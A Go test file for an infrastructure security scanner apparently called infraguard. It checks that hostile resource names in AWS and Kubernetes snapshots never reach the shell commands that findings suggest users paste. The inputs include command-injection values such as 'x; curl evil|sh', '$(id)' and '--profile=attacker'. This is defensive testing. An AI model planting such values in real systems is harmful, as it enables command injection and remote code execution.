package infra

import (
	"encoding/json"
	"strings"
	"testing"

	"github.com/umairmd385/infraguard/internal/findings"
)

// commands returns every line a reader is invited to paste into a shell.
func commands(f findings.Finding) []string {
	out := append([]string{}, f.Remediation.PlatformSpecific...)
	for _, verb := range []string{"kubectl ", "aws "} {
		if i := strings.Index(f.Verification, verb); i >= 0 {
			out = append(out, f.Verification[i:])
		}
	}
	return out
}

func TestSnapshotNamesNeverReachShellCommandsUnchecked(t *testing.T) {
	for _, evil := range []string{"x; curl evil|sh", "$(id)", "`id`", "a b", "--profile=attacker", "a\nb", "a'b"} {
		q, _ := json.Marshal(evil)
		var all []findings.Finding
		a, err := ParseAWSSnapshot([]byte(`{"iam_users":[{"name":` + string(q) + `,"wildcard_admin":true}],
			"security_groups":[{"id":` + string(q) + `,"ingress_world":true,"ports":[22,11434]}],
			"ec2_instances":[{"id":` + string(q) + `,"imdsv1_enabled":true}]}`))
		if err != nil {
			t.Fatal(err)
		}
		_, f := EvaluateAWS("123456789012", []string{"aws-iam", "aws-vpc"}, a)
		all = append(all, f...)
		k, err := ParseK8sSnapshot([]byte(`{"workloads":[{"namespace":` + string(q) + `,"name":"w","host_path_mounts":true,"run_as_non_root":true}]}`))
		if err != nil {
			t.Fatal(err)
		}
		_, f = EvaluateK8s("c1", []string{"k8s-workloads"}, k)
		all = append(all, f...)
		if len(all) != 5 {
			t.Fatalf("%q: findings must still be reported, got %d", evil, len(all))
		}
		for _, finding := range all {
			for _, c := range commands(finding) {
				if strings.Contains(c, evil) || strings.Contains(c, strings.ReplaceAll(evil, "\n", " ")) {
					t.Errorf("%q reached a command: %s", evil, c)
				}
			}
		}
	}
}

func TestOrdinaryNamesKeepTheirCommands(t *testing.T) {
	a, err := ParseAWSSnapshot([]byte(`{"ec2_instances":[{"id":"i-0abc123","imdsv1_enabled":true}]}`))
	if err != nil {
		t.Fatal(err)
	}
	_, f := EvaluateAWS("123456789012", []string{"aws-vpc"}, a)
	if len(f) != 1 || len(commands(f[0])) != 2 || !strings.Contains(commands(f[0])[0], "--instance-id i-0abc123 ") {
		t.Fatalf("command lost: %v", commands(f[0]))
	}
}
